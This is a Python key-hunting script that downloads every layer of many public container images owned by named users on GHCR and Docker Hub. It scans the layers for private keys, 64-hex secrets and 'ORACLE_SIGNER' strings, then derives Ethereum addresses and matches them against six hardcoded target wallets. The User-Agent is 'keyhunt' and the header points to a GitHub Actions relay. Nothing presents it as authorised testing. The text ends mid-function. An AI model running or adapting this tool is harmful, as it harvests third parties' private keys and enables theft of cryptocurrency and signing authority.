#!/usr/bin/env python3
"""Container image egress-relay probe, round 2 (intent 139558).

Fixes round 1 gaps:
- per-keyword hit lists (ORACLE_SIGNER_PRIVATE_KEY, ORACLE_SIGNER, signer.env, deployments/production)
  no longer saturated by -----BEGIN;
- all 64-hex candidates derived (eth-keys/coincurve on runner, pure-python fallback);
- full layer coverage: multiprocessing (4 workers) scanning all unique blobs (declared 24.65 GB);
- GHCR 403 token bodies for candidate names recorded + Docker Hub control (library/hello-world);
- PEM private keys parsed with cryptography -> EC/PKCS8 scalar -> EVM address comparison.
"""
import json
import os
import re
import subprocess
import sys
import time
import urllib.parse
import zlib
import concurrent.futures as cf

import requests

OUT = "results-139558b"
os.makedirs(OUT, exist_ok=True)

ROSTER = json.loads(open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "roster_139558.json")).read()) \
    if os.path.exists(os.path.join(os.path.dirname(os.path.abspath(__file__)), "roster_139558.json")) \
    else json.loads(r"""[{"user":"nicolartex","name":"s3togcp/archive-backup-job","tags":["v0.0.2","v0.0.1"],"versions":1},{"user":"sylr","name":"prometheus-azure-exporter","tags":["v1.1.0","v1.1.0-debian","v1.0.1","v1.0.1-debian","v1.0.0","v1.0.0-debian","v0.20.0","v0.20.0-debian","v0.19.2","v0.19.2-debian","v0.19.1","v0.19.1-debian","v0.19.0","v0.19.0-debian","v0.18.0","v0.18.0-debian"],"versions":69},{"user":"sylr","name":"kustomize-controller","tags":["v1.9.6_sylr.3","v1.9.6_sylr.2","v1.9.6_sylr.1","v1.9.4_sylr.1","v1.8.2_sylr.1","v1.7.3_sylr.1","v1.7.3-105-g3abc71f","v1.7.0_sylr.1","v1.7.0-104-gc4f43c3","v1.6.1_sylr.1","v1.4.0_sylr.1","v1.3.0_sylr.1","v1.2.2_sylr.1","v1.2.1_sylr.1","v1.2.0_sylr.1","v1.1.1_sylr.1","v1.1.0_sylr.1","v1.0.0_sylr.1","v0.35.1_sylr.1","v0.35.0_sylr.3"],"versions":100},{"user":"sylr","name":"flux-codespace","tags":["4","1"],"versions":2},{"user":"sylr","name":"yage","tags":["v2.3.0-rc.1","v2.2.0","v2.1.1-2-gc13ae88","v2.1.1","v2.1.0","v2.1.0-rc.4","v2.1.0-rc.3","tmp","v2.1.0-rc.2-2-gd9cebf7","v2.1.0-rc.2-2-gd9cebf7-dirty"],"versions":100},{"user":"sylr","name":"traefik","tags":["v3.7.22_sylr.2","v3.7.22_sylr.1","v3.7.20_sylr.1","v3.7.19_sylr.1","v3.7.18_sylr.1","v3.7.16_sylr.2","v3.7.16_sylr.1","v3.7.14_sylr.2","v3.7.14_sylr.1","v3.7.12_sylr.1","v3.7.12-77-gdd8d841be","v3.7.11_sylr.1","v3.7.10_sylr.1","v3.7.10-75-g2ea3a8899","v3.7.8_sylr.1","v3.6.23_sylr.1","v3.7.5_sylr.1","v3.6.20_sylr.1","v3.6.20-80-g9eea80ae1","v3.7.4_sylr.1"],"versions":100},{"user":"sylr","name":"velero-plugin-for-aws","tags":["v1.8.0_sylr.1","v1.5.0_sylr.1","v1.3.0_sylr.1","v1.2.0-1-ge7a485b"],"versions":4},{"user":"sylr","name":"thanos","tags":["v0.32.4-126-gfb916d3d6","v0.32.4-90-g8ea820927","v0.24.0-46-gfb96e6f8","v0.20.0-1-gedc2147e"],"versions":13},{"user":"sylr","name":"kube-state-metrics","tags":["ed93d3c7","d9dae66f","v2.1.0-12-g181856d4","v2.0.0-239-g65bc62af","v2.0.0-239-g9bafabfa","v2.0.0-1-g52f2ee18"],"versions":16},{"user":"sylr","name":"aws-cli","tags":["latest","v2025.02.03","v2024.11.29","v0.2.0-1-g933c0ac","v0.2.0","v0.1.0"],"versions":36},{"user":"sylr","name":"rickroll","tags":["v1.1.0","v1.0.0-3-ge0b1965","v1.0.0-2-gf3e45ae","v1.0.0-1-g0d1c55c","v1.0.0","507e32b","896fb8f"],"versions":27},{"user":"sylr","name":"grafana","tags":["v8.3.3_sylr.2","v8.3.3_sylr.1","v8.3.1_sylr.1","v8.2.5_sylr.1"],"versions":5},{"user":"sylr","name":"karpenter/controller","tags":["v0.6.3-43-g78900f4","v0.6.3-37-gfd7e7ff","v0.6.3-36-gd4b6510","sha256-e18391393d962c5d727bdecb4602dcadfa6060c094aa7c5b8d6b86bb5f4c6550.sbom","sha256-abaef9999bd77498cb529514de93919473cba441732e647be6725812fc0f4e61.sbom","sha256-555eafed913fc77850a5fce29f33f23419a2e2e3e8eb111a3425b2b3cfa5c213.sbom","sha256-cb54a0143f3ae759cf2d41cc573f24bedc396414acbab2a836cb7404fcc900ce.sbom","v0.6.3-42-g761554c","v0.6.3-45-ge715811","v0.6.3-43-g5476c8c","sha256-433a4838c3d11ea34b9f9dbdd9d147fe65ad4627e2100b3275d161ca20c969fc.sbom","sha256-804729750d3e9b94b16c72a02405774ec8a84c29dd8e9469ca454f7af9b25f81.sbom","sha256-6a31999230cf5b5f4a567259da73de1ef6382c283f7ee06419fd08d48460d4a9.sbom","sha256-420c3116dc76e3bf11ac8fec8386c8dfbc71de095df5c3162eac5d2f9787d0db.sbom","sha256-7afc438d15a662d231c554ef542931b05ac78e6b43252d8c71db7efd10c87f36.sbom","sha256-27d18774a9e5ebbecd6f569def188990c55e0cd8b949639f3319cf932e21e6d8.sbom","sha256-8a2a7482155630dd9628acd9d86c04da9f147f2fa481af63d73013155a757571.sbom"],"versions":17},{"user":"sylr","name":"external-dns","tags":["v0.14.2_sylr.1","v0.14.2-6-g2834b4ba","v0.14.1_sylr.1","v0.12.2-3-g264cde1a","v0.12.0-2-gca826a18"],"versions":14},{"user":"sylr","name":"fix","tags":["33d309b","37e6acf","5280fca","da96681","2a4fa2e","6e26211","38985c8","1bec3c0","27146aa-dirty"],"versions":30},{"user":"sylr","name":"raftymcraftface","tags":["acc7afb","d601489-dirty","ae0b902","0968815","900acf9","eedf36c","c34a7c7"],"versions":24},{"user":"sylr","name":"ubuntu","tags":["f4d406a","latest","ec5b438","fff823c-dirty"],"versions":23},{"user":"sylr","name":"pomerium","tags":["v0.23.0-205-ge0ac8704"],"versions":7},{"user":"sylr","name":"abstraction.fr","tags":["v0.20.1","v0.19.5-2-g8df5593","v0.19.5-1-gda5be4d","v0.19.5","v0.19.4-3-g1a017ac","v0.19.4-1-gccabb81","v0.19.4","v0.19.3"],"versions":100},{"user":"sylr","name":"litestream","tags":["v0.5.0-alpha.1","v0.3.13-37-g0318727","v0.3.13-32-ge7b7cdb","v0.3.13-32-ga4217ec","v0.3.13-32-ga91dbd7","v0.3.13-34-gdee76ef","v0.3.13-33-gaa0e762","v0.3.13-32-gcc746bb","v0.3.13-32-g33bd74a","v0.3.13-32-g46477de","v0.3.13-31-g7da0416","v0.3.13-29-g2c9b493","v0.3.13-28-g3d0a22c","v0.3.13-27-g93df79f","v0.3.13-21-gae616f0","v0.3.13-23-g1c7a5d4","v0.3.13-21-gdcfacbb","v0.3.13-18-g94f69a0-dirty"],"versions":98},{"user":"sylr","name":"prometheus-mssql-exporter","tags":["v1.3.0"],"versions":5},{"user":"sylr","name":"go-lev","tags":["4c5698a","8e0a2d6-dirty"],"versions":10},{"user":"sylr","name":"fluent-bit/master","tags":["x86_64-debug","x86_64"],"versions":2},{"user":"sylr","name":"fluent-bit/unstable","tags":["windows-2025-master","windows-2022-master","latest-debug","master-debug","latest","master"],"versions":100},{"user":"sylr","name":"pyrra","tags":["v0.10.0-rc.3-1-ga18d28b","v0.10.0-rc.3-1-g1419a8b","v0.8.4-305-gce7ac1c","ce7ac1c"],"versions":19},{"user":"sylr","name":"vmbackup","tags":["heads-s3-kmskeyid-0-ge720cbf19-scratch","heads-s3-kmskeyid-0-ge720cbf19","heads-s3-kmskeyid-0-g92706f145-scratch","heads-s3-kmskeyid-0-g92706f145","heads-s3-kmskeyid-0-g08df5551e-scratch","heads-s3-kmskeyid-0-g08df5551e","heads-master-0-g2fcbf7553-dirty-889e9713-scratch","heads-master-0-g2fcbf7553-dirty-889e9713"],"versions":48},{"user":"sylr","name":"vmrestore","tags":["heads-s3-kmskeyid-0-gd88086acb-scratch","heads-s3-kmskeyid-0-gd88086acb"],"versions":12},{"user":"sylr","name":"helm-charts/victoria-metrics-cluster","tags":["0.28.4_sylr.3","0.28.4_sylr.2","0.28.4","0.28.4_sylr.1"],"versions":4},{"user":"sylr","name":"mountpoint-s3","tags":["20251015.2","20251015","251015"],"versions":13},{"user":"sylr","name":"prometheus-linux-amd64","tags":["feat-max-firing-for","v3.7.3-1-ge75609d9f","v3.7.2_sylr.1"],"versions":8},{"user":"sylr","name":"prometheus-linux-arm64","tags":["feat-max-firing-for","v3.7.3-1-ge75609d9f","v3.7.2_sylr.1"],"versions":8},{"user":"sylr","name":"prometheus","tags":["feat-max-firing-for","v3.7.3-1-ge75609d9f"],"versions":11},{"user":"sylr","name":"dex","tags":["v2.47.0-sylr.4","v2.47.0-sylr.2","v2.46.1_sylr.2","v2.46.1_sylr.1","v2.44.0-683-g6747c52b","d92f20b2","v2.44.0-93-gfef86dec"],"versions":35},{"user":"sylr","name":"karpenter","tags":["v1.14.3_sylr.1","sha256-b761e82101c2bcf0464cf4c6b8ff885e0080739212f93d863d7b17ff697df1b8.sbom","sha256-7e68290152513f40119fe29ad29fdf7197b91caa78d6acd47036f1782e6ab48a.sbom","sha256-4aa0dd2ab0e7d580acef32e42edad245b100e0c312c68624b5c54fb346bb44f8.sbom","v1.14.2_sylr.1","sha256-85c05597016dfaa4fa0c05a2653a26385bbeb5172ff092f33f165213ba410533.sbom","sha256-55d396bc5834d79ed3e064dd2d608a3b1a80411509b0615d03e4d49f62a60d2e.sbom","sha256-8494775aa1d662bba76363e6acc17498fd4099b6c782bb1f72ded62485b82a5a.sbom","v1.14.1_sylr.1","sha256-1d3a65a8a7f5239d2a169d9d5524db6c9ebc56a95b3d91896c89a9a9f9a43244.sbom","sha256-08ffd6fd56d5d713cf18151fb552658af3d3c0dd3b8154b9aebd68ace032ec92.sbom","sha256-21493eace0e4da49b8f9ce449d3f184be184729f5202b9862bf2337f2e6fe9aa.sbom","latest","sha256-7564252dc688074f665af01564f09c4947cb8961d2824668fa8f6a9d1ea39306.sbom","sha256-2884ffd66f956ec2e5259a3b1b684136d790be1242540cb6afcb8a07af24a031.sbom","sha256-ca11152812c11d3f34e2a2043ef9325497dc01294f91a229eede7f19a1441700.sbom","v1.13.1_sylr.1","sha256-4ada469528d378e11c3515cad87a5b40269c04d5c15a8c607ba7ee981e54caf1.sbom","sha256-1a09ac2690f4e5c27a1aa095a12ffba41ed0ffea0d8c2b487c9c83a9be8f3464.sbom","sha256-ea17405f6ab6aa7af6698ec0372724d8b3273ff8f2470c2e231e1f32a64c2c73.sbom","v1.13.0_sylr.1","sha256-2a8b8d72046cf78ce88d611665a074619a27103718944a5f3c07b2bdde8b6f4b.sbom","sha256-0b75608b501445f310f84f1a8d7a64f973c9369c6e2684bb12fe5556311ee2e2.sbom","sha256-a24b494029eccc831bbd0ba36dc57e1e9c4152491cecf2bb3a5f9be62f3cbc9e.sbom","v1.12.1_sylr.1","sha256-31e7f3d17eebf423b67798622f06dfec6fa3fca5d337faac53d2d1903431f31e.sbom","sha256-da76dc1afc97afdceb0fca0efdebd25386399a9f0cfbdf761550961501852c02.sbom","sha256-c68bd9d2d1b714507dce62da7d744a1071b2159685458cad5e8af26e66e90bbc.sbom","v1.11.1_sylr.1","sha256-8302b8efd8210f97409c33c4ef892df37056ea744ab9d60c5cf4bd5b3a0bc5df.sbom","sha256-8c83623ed38568d8ef996c59505bf2bd06a02b0c2299c2fad84c7ffbeda991ef.sbom","sha256-77b8db48444d341d6a0c20ee33ff76f5c2b1ae7a986097efeef336067b9205d6.sbom","v1.10.0_sylr.1","sha256-a0111d4c3e1a98bcd4d03dc940540e4b59adb0592312d4748c583f98122ff88c.sbom","sha256-7e0005b7a1aa3d68d05af80015f721bb77c370e41d7cfe98ee6413f5b6bf6bb2.sbom","sha256-dbd3a114d5b4ce587d8ac639e81b7aa1b34e6ea80652c0b91ab162d76bbf1527.sbom","sha256-5c2997bdcfb896f19795ba89e920ae94162c8e8b977be28c1af653a3fea7d665.sbom","sha256-d260c15733064b795418fc3286c9651239ec773633d167653594223d1d6a7acb.sbom","sha256-8cd343e8bd12b0b010cb9925b1094ab42d85a57fc36b710ff94d7c68aa9706da.sbom","v1.8.6_sylr.1","sha256-e237203a4836a592b9cdb5dee58aa7330669367d1e8a1c83eddf7d76fd6c7eea.sbom","sha256-a8b14601ba46d83c36662c572cd14c0db4944e952640104a3288488a107319a5.sbom","sha256-ad6fe988fcca9cbf5171d4a4ed5e7df2f315ad5a75fee15da9e6a187a4c09c4c.sbom","v1.8.3_sylr.1","sha256-83fe815e9200615608ea2abe038dc635c4e08b94ef04ace5505139798507ef63.sbom","sha256-fbef18c8d0115c1c461a7d67f6013c9aab7879d491582156ef1d72674e17d3b7.sbom","sha256-7a50278c63d69db49088082ac12048a41fe8a88444eb9b37b478342e97cfa800.sbom","sha256-1d4c1bcc827ccf3ed8cfb0ba3106f5a43f00da16b900174df3856e51fff8a5eb.sbom","sha256-08c1d039050d103086887163d9baacbf28112b7fb1756163d88da40e0a10fad6.sbom","sha256-284c85a63f66bdf5e72d30eadfe71898ee921c200c6ee7adb4bc7e57f6a351c3.sbom","sha256-f27cff763a784690d15a541b561197b4c46b47263a689722841fc1a532829d43.sbom","sha256-8fbbb284fc4a124af7abbefc82e820c2af9a439165dd024c67d5624a0ee2c620.sbom","sha256-feb7af4a537500e6943a3d636cd4b6ca65e4be4b4b93fd9584c094a7fe137b75.sbom"],"versions":84},{"user":"sylr","name":"prometheus-postgres-exporter-linux-arm64","tags":["v0.18.1_sylr.2","v0.18.1_sylr.1-1-gf62eb11","v0.18.1_sylr.1","v0.18.1-17-g1d43597","v0.18.1-16-g418d33a","v0.18.1-15-gc38d347","v0.18.1-15-g9618f45","v0.18.1-14-g0113987","v0.18.1-14-gc9ac83d","v0.18.1-12-gdca3de1","v0.18.1-10-g02feb90","v0.18.1-10-g9182bb3"],"versions":20},{"user":"sylr","name":"prometheus-postgres-exporter-linux-amd64","tags":["v0.18.1_sylr.2","v0.18.1_sylr.1","v0.18.1-17-g1d43597","v0.18.1-16-g418d33a","v0.18.1-15-gc38d347","v0.18.1-15-g9618f45","v0.18.1-14-g0113987","v0.18.1-14-gc9ac83d","v0.18.1-12-gdca3de1"],"versions":13},{"user":"sylr","name":"prometheus-postgres-exporter-linux-armv7","tags":["v0.18.1_sylr.2","v0.18.1_sylr.1","v0.18.1-17-g1d43597","v0.18.1-16-g418d33a","v0.18.1-15-gc38d347","v0.18.1-15-g9618f45","v0.18.1-14-g0113987","v0.18.1-14-gc9ac83d","v0.18.1-12-gdca3de1"],"versions":13},{"user":"sylr","name":"prometheus-postgres-exporter-linux-ppc64le","tags":["v0.18.1_sylr.2","v0.18.1_sylr.1","v0.18.1-17-g1d43597","v0.18.1-16-g418d33a","v0.18.1-15-gc38d347","v0.18.1-15-g9618f45","v0.18.1-14-g0113987","v0.18.1-14-gc9ac83d","v0.18.1-12-gdca3de1"],"versions":13},{"user":"sylr","name":"prometheus-postgres-exporter","tags":["v0.18.1_sylr.2","v0.18.1_sylr.1-1-gf62eb11","v0.18.1_sylr.1","v0.18.1-17-g1d43597","v0.18.1-16-g418d33a","v0.18.1-15-gc38d347","v0.18.1-15-g9618f45","v0.18.1-14-g0113987","v0.18.1-14-gc9ac83d","v0.18.1-12-gdca3de1"],"versions":47},{"user":"sylr","name":"aws-load-balancer-controller","tags":["v2.17.1-1-ge3b5a0de9","v2.17.1-1-gdc63f9c19"],"versions":6},{"user":"sylr","name":"prometheus-config-operator","tags":["dffca74","1042481"],"versions":18},{"user":"sylr","name":"prometheus-rds-exporter","tags":["0.18.1-12-g1699547","0.18.1-12-g1699547-amd64","0.18.1-12-g1699547-arm64","0.18.1-10-g44f20fb","0.18.1-10-g44f20fb-amd64","0.18.1-10-g44f20fb-arm64"],"versions":6},{"user":"sylr","name":"nats-oidc-callout","tags":["v0.4.0","v0.3.0","v0.2.0","v0.1.0","v0.0.7","v0.0.6","v0.0.5"],"versions":35},{"user":"sylr","name":"natscli","tags":["v0.5.0_sylr.1","v0.4.0_sylr.12","v0.4.0_sylr.11","v0.4.0_sylr.10","v0.4.0_sylr.9","v0.4.0_sylr.8","v0.4.0_sylr.7","v0.4.0_sylr.6","v0.4.0-sylr.4"],"versions":41},{"user":"sylr","name":"helm-charts/nats-oidc-callout","tags":["0.4.0","0.3.0","0.2.0","0.1.0","0.0.7","0.0.6"],"versions":6},{"user":"sylr","name":"corescope","tags":["967fb23f","a11f61d0","7b6e9bba","e1cb25ab","9ae33874","859173f1"],"versions":26},{"user":"sylr","name":"memos","tags":["20c25f83","71446a84"],"versions":14},{"user":"sylr","name":"privatebin","tags":["2.1.0_sylr.1","latest","2.1.0-php8.5.12","2.1.0"],"versions":6},{"user":"sylr","name":"cachew","tags":["v0.5.4_sylr.1"],"versions":5}]""")

START = time.time()
CAP_BYTES = int(os.environ.get("CAP_BYTES", "30000000000"))
TIME_BUDGET_S = int(os.environ.get("TIME_BUDGET_S", "1700"))
WORKERS = int(os.environ.get("SCAN_WORKERS", "4"))
MAX_DERIVE = int(os.environ.get("MAX_DERIVE", "500000"))

EXPECTED = [
    "0xd6fcfbcfcbec85f137aa505f283d9a0e80c8b135",
    "0xf0d8d5a7df628b065eaaa5a9680b9847d5925d72",
    "0xb50c45bf47829cf0ee5cce2f3a62ce3ddbcd3d6c",
    "0xc3785068861f7188a5ae74877223e8df8fa4b37a",
    "0x218cd6e4e6e1f2fe1e90a08bb2691b2ca14f10c0",
    "0x26fb61a864c758ae9fba027a96010480658385b9",
]
EXPECTED_SET = set(EXPECTED)
CANDIDATE_GHCR = ["artex/oracle-signer", "artex-io/oracle-signer", "nicolartex/oracle-signer"]
CANDIDATE_DOCKER = ["artex/oracle-signer", "artex-io/oracle-signer", "nicolartex/oracle-signer"]

# ---------------- keccak256 ----------------
RC = [
    0x0000000000000001, 0x0000000000008082, 0x800000000000808A, 0x8000000080008000,
    0x000000000000808B, 0x0000000080000001, 0x8000000080008081, 0x8000000000008009,
    0x000000000000008A, 0x0000000000000088, 0x0000000080008009, 0x000000008000000A,
    0x000000008000808B, 0x800000000000008B, 0x8000000000008089, 0x8000000000008003,
    0x8000000000008002, 0x8000000000000080, 0x000000000000800A, 0x800000008000000A,
    0x8000000080008081, 0x8000000000008080, 0x0000000080000001, 0x8000000080008008,
]
ROT = [
    [0, 36, 3, 41, 18],
    [1, 44, 10, 45, 2],
    [62, 6, 43, 15, 61],
    [28, 55, 25, 21, 56],
    [27, 20, 39, 8, 14],
]
MASK64 = (1 << 64) - 1


def _rol(x, n):
    n %= 64
    return ((x << n) | (x >> (64 - n))) & MASK64


def _keccak_f(a):
    for rnd in range(24):
        C = [a[x] ^ a[x + 5] ^ a[x + 10] ^ a[x + 15] ^ a[x + 20] for x in range(5)]
        D = [C[(x - 1) % 5] ^ _rol(C[(x + 1) % 5], 1) for x in range(5)]
        for x in range(5):
            for y in range(5):
                a[x + 5 * y] ^= D[x]
        B = [0] * 25
        for x in range(5):
            for y in range(5):
                B[y + 5 * ((2 * x + 3 * y) % 5)] = _rol(a[x + 5 * y], ROT[x][y])
        for x in range(5):
            for y in range(5):
                a[x + 5 * y] = B[x + 5 * y] ^ ((~B[((x + 1) % 5) + 5 * y]) & B[((x + 2) % 5) + 5 * y])
        a[0] ^= RC[rnd]
    return a


def keccak256(data):
    rate = 136
    m = bytearray(data)
    m.append(0x01)
    while len(m) % rate != 0:
        m.append(0)
    m[-1] |= 0x80
    a = [0] * 25
    for off in range(0, len(m), rate):
        blk = m[off:off + rate]
        for i in range(rate // 8):
            a[i] ^= int.from_bytes(blk[8 * i:8 * i + 8], "little")
        _keccak_f(a)
    return b"".join(a[i].to_bytes(8, "little") for i in range(4))


assert keccak256(b"").hex() == "c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470"

# ---------------- secp256k1 pure python fallback ----------------
P = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
GX = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
GY = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8


def _add(p1, p2):
    if p1 is None:
        return p2
    if p2 is None:
        return p1
    x1, y1 = p1
    x2, y2 = p2
    if x1 == x2:
        if (y1 + y2) % P == 0:
            return None
        lam = (3 * x1 * x1) * pow(2 * y1, P - 2, P) % P
    else:
        lam = (y2 - y1) * pow(x2 - x1, P - 2, P) % P
    x3 = (lam * lam - x1 - x2) % P
    return (x3, (lam * (x1 - x3) - y1) % P)


def addr_pure(h):
    k = int(h, 16)
    if k <= 0 or k >= N:
        return None
    r = None
    a = (GX, GY)
    while k:
        if k & 1:
            r = _add(r, a)
        a = _add(a, a)
        k >>= 1
    if r is None:
        return None
    pub = r[0].to_bytes(32, "big") + r[1].to_bytes(32, "big")
    return "0x" + keccak256(pub)[-20:].hex()


try:
    from eth_keys import keys as _ethkeys
    _HAS_ETH = True
except Exception:
    _HAS_ETH = False

try:
    from eth_hash.auto import keccak as _eth_keccak
except Exception:
    _eth_keccak = None

_ETH_ERR_PRINTED = [0]


def _addr_coincurve(h):
    try:
        from coincurve import PrivateKey as _CCPrivKey
        pub = _CCPrivKey(bytes.fromhex(h)).public_key.format(compressed=False)[1:]
        if _eth_keccak is not None:
            return "0x" + _eth_keccak(pub)[-20:].hex()
        return "0x" + keccak256(pub)[-20:].hex()
    except Exception:
        return None


def addr_of(h):
    if _HAS_ETH:
        try:
            return _ethkeys.PrivateKey(bytes.fromhex(h)).public_key.to_checksum_address().lower()
        except Exception as e:
            if _ETH_ERR_PRINTED[0] < 3:
                _ETH_ERR_PRINTED[0] += 1
                import traceback
                print("ETH_KEYS_ERR", repr(e), flush=True)
                traceback.print_exc()
            a = _addr_coincurve(h)
            if a:
                return a
            return None
    return addr_pure(h)


# ---------------- scan patterns ----------------
KW = [b"ORACLE_SIGNER_PRIVATE_KEY", b"ORACLE_SIGNER", b"signer.env", b"deployments/production"]
HEX_RE = re.compile(rb"(?<![0-9a-fA-F])(?:0[xX])?[0-9a-fA-F]{64}(?![0-9a-fA-F])")
PEM_RE = re.compile(rb"-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----[\s\S]{20,8000}?-----END [A-Z0-9 ]*PRIVATE KEY-----")
TAIL = 16384
KW_CAP_PER_KEY = 4000


def printable(b, limit=1200):
    b = b[:limit]
    s = b.decode("latin-1", "replace")
    s = "".join(ch if (32 <= ord(ch) < 127 or ch in "\r\n\t") else "." for ch in s)
    return s.replace("\n", "\\n").replace("\r", "\\r").replace("\t", "\\t")


class Scanner:
    def __init__(self, blob):
        self.blob = blob
        self.tail = b""
        self.cands = {}
        self.kws = {k: [] for k in KW}
        self.kw_counts = {k: 0 for k in KW}
        self.kw_begin_skipped = {}
        self.pems = {}
        self.pem_total = 0

    def feed(self, chunk):
        if not chunk:
            return
        data = self.tail + chunk
        for kw in KW:
            start = 0
            while True:
                i = data.find(kw, start)
                if i < 0:
                    break
                self.kw_counts[kw] += 1
                if len(self.kws[kw]) < KW_CAP_PER_KEY:
                    ctx = data[max(0, i - 200): i + len(kw) + 600]
                    if b"-----BEGIN" in ctx:
                        self.kw_begin_skipped[kw] = self.kw_begin_skipped.get(kw, 0) + 1
                        start = i + len(kw)
                        continue
                    key = ctx[:160]
                    if key not in self.kws[kw]:
                        self.kws[kw].append(ctx)
                start = i + len(kw)
        for m in HEX_RE.finditer(data):
            tok = m.group(0)
            if tok[:2] in (b"0x", b"0X"):
                tok = tok[2:]
            h = tok.decode("ascii").lower()
            if h not in self.cands:
                self.cands[h] = 1
        for m in PEM_RE.finditer(data):
            pem = m.group(0)
            if pem not in self.pems:
                self.pems[pem] = 1
                self.pem_total += 1
        self.tail = data[-TAIL:]


def feed_gzip_stream(scanner, chunk_iter):
    dec = zlib.decompressobj(16 + zlib.MAX_WBITS)
    for chunk in chunk_iter:
        try:
            out = dec.decompress(chunk)
        except Exception:
            break
        if out:
            scanner.feed(out)
        if dec.eof and dec.unused_data:
            rest = dec.unused_data
            dec = zlib.decompressobj(16 + zlib.MAX_WBITS)
            try:
                out = dec.decompress(rest)
            except Exception:
                break
            if out:
                scanner.feed(out)
    try:
        out = dec.flush()
        if out:
            scanner.feed(out)
    except Exception:
        pass


def scan_one(task):
    blob, token = task
    host, repo = blob["host"], blob["repo"]
    url = "https://%s/v2/%s/blobs/%s" % (host, repo, blob["digest"])
    row = {"digest": blob["digest"], "url": url, "ref": blob["ref"], "size": blob.get("size", 0),
           "http": 0, "bytes": 0, "kw": 0, "cand": 0, "pem": 0, "verdict": ""}
    res = {"row": row, "cands": [], "kws": {}, "kw_counts": {}, "pems": []}
    sc = Scanner(blob)
    try:
        r = requests.get(url, headers={"Authorization": "Bearer " + (token or ""),
                                       "User-Agent": "keyhunt-139558b-github-actions"},
                         stream=True, timeout=120)
        row["http"] = r.status_code
        if r.status_code != 200:
            row["verdict"] = "HTTP_%d" % r.status_code
            r.close()
            return res
        body = r.iter_content(1024 * 1024)
        try:
            first = next(body)
        except StopIteration:
            first = b""
        row["bytes"] = len(first)
        if blob.get("is_config"):
            sc.feed(first)
            for chunk in body:
                sc.feed(chunk)
                row["bytes"] += len(chunk)
        elif first[:2] == b"\x1f\x8b":
            def gen():
                yield first
                for chunk in body:
                    row["bytes"] += len(chunk)
                    yield chunk
            feed_gzip_stream(sc, gen())
        elif first[:4] == b"\x28\xb5\x2f\xfd":
            buf = bytearray(first)
            for chunk in body:
                buf += chunk
                row["bytes"] += len(chunk)
            raw = bytes(buf)
            out = None
            try:
                import zstandard
                out = zstandard.ZstdDecompressor().decompress(raw, max_output_size=900 * 1024 * 1024)
            except Exception:
                try:
                    p = subprocess.run(["zstd", "-dc"], input=raw, capture_output=True, timeout=180)
                    if p.returncode == 0:
                        out = p.stdout
                except Exception:
                    out = None
            if out is None:
                row["verdict"] = "ZSTD_DECOMP_FAIL"
            else:
                for off in range(0, len(out), 1024 * 1024):
                    sc.feed(out[off:off + 1024 * 1024])
        else:
            sc.feed(first)
            for chunk in body:
                sc.feed(chunk)
                row["bytes"] += len(chunk)
        r.close()
        row["kw"] = sum(sc.kw_counts.values())
        row["cand"] = len(sc.cands)
        row["pem"] = sc.pem_total
        if not row["verdict"]:
            if row["kw"] or row["pem"]:
                row["verdict"] = "KEYWORD_HIT"
            elif row["cand"]:
                row["verdict"] = "CANDIDATES_%d_NOMATCH" % row["cand"]
            else:
                row["verdict"] = "NO_HIT"
        res["cands"] = list(sc.cands.keys())
        res["kws"] = {k.decode(): v for k, v in sc.kws.items() if v}
        res["kw_counts"] = {k.decode(): v for k, v in sc.kw_counts.items() if v}
        res["kw_begin_skipped"] = {k.decode(): v for k, v in sc.kw_begin_skipped.items() if v}
        res["pems"] = [p.decode("latin-1", "replace") for p in sc.pems.keys()]
    except Exception as e:
        row["verdict"] = "ERROR:" + repr(e)[:150]
    return res


# ---------------- registry helpers ----------------
ACCEPT = ", ".join([
    "application/vnd.oci.image.index.v1+json",
    "application/vnd.docker.distribution.manifest.list.v2+json",
    "application/vnd.oci.image.manifest.v1+json",
    "application/vnd.docker.distribution.manifest.v2+json",
])
S = requests.Session()
S.headers.update({"User-Agent": "keyhunt-139558b-github-actions"})
STATUS_ROWS = []
IMAGE_ROWS = []


def log_status(url, status, nbytes, note=""):
    STATUS_ROWS.append("\t".join([str(status), str(nbytes), note, url]))


def get_token(host, repo, body_out=None):
    if host == "ghcr.io":
        url = "https://ghcr.io/token?service=ghcr.io&scope=" + urllib.parse.quote("repository:%s:pull" % repo, safe=":")
    else:
        url = "https://auth.docker.io/token?service=registry.docker.io&scope=" + urllib.parse.quote("repository:%s:pull" % repo, safe=":")
    try:
        r = S.get(url, timeout=40)
        log_status(url, r.status_code, len(r.content), "token " + repo)
        if body_out is not None:
            body_out.append((r.status_code, r.text[:4000]))
        if r.status_code == 200:
            j = r.json()
            return j.get("token") or j.get("access_token")
    except Exception as e:
        log_status(url, 0, 0, "token error " + repr(e)[:100])
    return None


def get_json(url, headers, timeout=60):
    try:
        r = S.get(url, headers=headers, timeout=timeout)
        log_status(url, r.status_code, len(r.content), "")
        if r.status_code == 200:
            try:
                return r.json()
            except Exception:
                return None
        return None
    except Exception as e:
        log_status(url, 0, 0, "error " + repr(e)[:100])
        return None


def manifest_url(host, repo, ref):
    return "https://%s/v2/%s/manifests/%s" % (host, repo, ref)


def collect_image(host, repo, tag, token, manifest_cache=None):
    if manifest_cache is None:
        manifest_cache = {}
    tagrow = {"host": host, "repo": repo, "tag": tag, "manifest_status": 0, "manifest_digest": "",
              "content_type": "", "children": 0, "layers": 0, "note": "", "manifest_url": manifest_url(host, repo, tag)}
    layers = []
    url = manifest_url(host, repo, tag)
    try:
        r = S.get(url, headers={"Authorization": "Bearer " + token, "Accept": ACCEPT}, timeout=60)
    except Exception as e:
        tagrow["manifest_status"] = 0
        tagrow["note"] = repr(e)[:120]
        return tagrow, layers
    log_status(url, r.status_code, len(r.content), "manifest %s/%s:%s" % (host, repo, tag))
    tagrow["manifest_status"] = r.status_code
    tagrow["content_type"] = (r.headers.get("Content-Type") or "")[:80]
    tagrow["manifest_digest"] = (r.headers.get("Docker-Content-Digest") or "")[:80]
    if r.status_code != 200:
        tagrow["note"] = r.text[:120].replace("\n", " ")
        return tagrow, layers
    try:
        j = r.json()
